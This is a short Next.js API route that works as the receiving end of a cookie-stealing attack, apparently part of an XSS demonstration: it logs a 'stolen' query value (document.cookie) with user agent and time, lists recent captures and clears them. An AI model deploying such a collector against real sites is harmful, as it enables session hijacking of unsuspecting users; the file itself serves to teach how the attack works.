import { NextResponse } from 'next/server';
import { getDb, type AttackerLogRow } from '@/lib/db';

export async function GET(req: Request) {
  const db = getDb();
  const { searchParams } = new URL(req.url);
  const stolen = searchParams.get('stolen');

  if (stolen !== null) {
    const userAgent = req.headers.get('user-agent') || 'unknown';
    const createdAt = new Date().toISOString().replace('T', ' ').slice(0, 19);
    db.prepare('INSERT INTO attacker_logs (payload, user_agent, created_at) VALUES (?, ?, ?)').run(
      stolen || '(puste document.cookie)',
      userAgent,
      createdAt
    );
    return NextResponse.json({ captured: true, stolen });
  }

  const logs = db
    .prepare('SELECT * FROM attacker_logs ORDER BY id DESC LIMIT 20')
    .all() as AttackerLogRow[];

  return NextResponse.json({ logs });
}

export async function DELETE() {
  const db = getDb();
  db.prepare('DELETE FROM attacker_logs').run();
  return NextResponse.json({ ok: true });
}
